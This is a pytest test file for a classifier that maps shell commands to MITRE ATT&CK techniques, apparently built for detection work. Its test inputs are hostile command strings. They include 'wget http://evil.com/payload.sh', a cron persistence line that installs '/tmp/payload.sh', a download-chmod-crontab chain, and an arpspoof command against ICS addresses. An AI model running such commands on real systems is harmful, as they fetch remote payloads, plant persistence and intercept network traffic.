"""
Tests for the Technique Classifier module.
"""

import pytest
from unittest.mock import MagicMock, patch
from mitre_auto_mapper.classifier import TechniqueClassifier, TechniqueMapping
from mitre_auto_mapper.parser import CommandParser


class TestTechniqueClassifier:
    """Test cases for TechniqueClassifier."""

    @pytest.fixture
    def classifier(self):
        return TechniqueClassifier(mappings_dir="mappings", domain="enterprise")

    @pytest.fixture
    def parser(self):
        return CommandParser()

    def test_regex_classify_wget(self, classifier, parser):
        """Test regex classification of wget command."""
        parsed = parser.parse("wget http://evil.com/payload.sh")
        mappings = classifier._regex_classify(parsed)

        assert len(mappings) > 0
        tech_ids = [m.technique_id for m in mappings]
        assert "T1105" in tech_ids

    def test_regex_classify_cron(self, classifier, parser):
        """Test regex classification of cron command."""
        parsed = parser.parse("echo '* * * * * /tmp/payload.sh' | crontab -")
        mappings = classifier._regex_classify(parsed)

        tech_ids = [m.technique_id for m in mappings]
        assert "T1053.003" in tech_ids

    def test_context_multiplier_system_dir(self, classifier, parser):
        """Test context multiplier boosts confidence in system directories."""
        # Command in /tmp (not system dir)
        parsed_tmp = parser.parse(
            "wget http://evil.com/payload.sh",
            {"cwd": "/tmp", "user": "www-data"}
        )
        mappings_tmp = classifier._regex_classify(parsed_tmp)
        conf_tmp = next(m.confidence for m in mappings_tmp if m.technique_id == "T1105")

        # Same command in /etc/cron.d (system dir)
        parsed_cron = parser.parse(
            "wget http://evil.com/payload.sh -O /etc/cron.d/update",
            {"cwd": "/etc/cron.d", "user": "root"}
        )
        mappings_cron = classifier._regex_classify(parsed_cron)
        conf_cron = next(m.confidence for m in mappings_cron if m.technique_id == "T1053.003")

        # Cron mapping should have higher confidence due to context
        assert conf_cron > conf_tmp

    def test_diamond_model_generation(self, classifier, parser):
        """Test Diamond Model metadata generation (Paper #2)."""
        parsed = parser.parse(
            "wget http://evil.com/payload.sh",
            {"hostname": "web-server-01"}
        )
        mappings = classifier._regex_classify(parsed)

        assert len(mappings) > 0
        dm = mappings[0].diamond_model
        assert "capability" in dm
        assert "infrastructure" in dm
        assert "victim" in dm
        assert dm["victim"] == "web-server-01"

    def test_kill_chain_mapping(self, classifier, parser):
        """Test Kill Chain phase mapping (Paper #2)."""
        parsed = parser.parse("wget http://evil.com/payload.sh")
        mappings = classifier._regex_classify(parsed)

        for m in mappings:
            assert m.kill_chain_phase in [
                "reconnaissance", "weaponization", "delivery",
                "exploitation", "installation", "c2", "actions_on_objectives"
            ]

    def test_classify_returns_top_five(self, classifier, parser):
        """Test that classify returns at most 5 mappings."""
        parsed = parser.parse("wget http://evil.com/payload.sh && chmod +x payload.sh && crontab -l")
        mappings = classifier.classify(parsed)

        assert len(mappings) <= 5
        # Should be sorted by confidence
        for i in range(len(mappings) - 1):
            assert mappings[i].confidence >= mappings[i + 1].confidence

    def test_classify_with_empty_input(self, classifier, parser):
        """Test classification with empty input."""
        parsed = parser.parse("")
        mappings = classifier.classify(parsed)
        assert len(mappings) == 0

    def test_ics_technique_detection(self, classifier, parser):
        """Test ICS-specific technique detection."""
        parsed = parser.parse("arpspoof -i eth0 -t 192.168.100.10 192.168.100.1")
        mappings = classifier._regex_classify(parsed)

        tech_ids = [m.technique_id for m in mappings]
        assert "T0830" in tech_ids
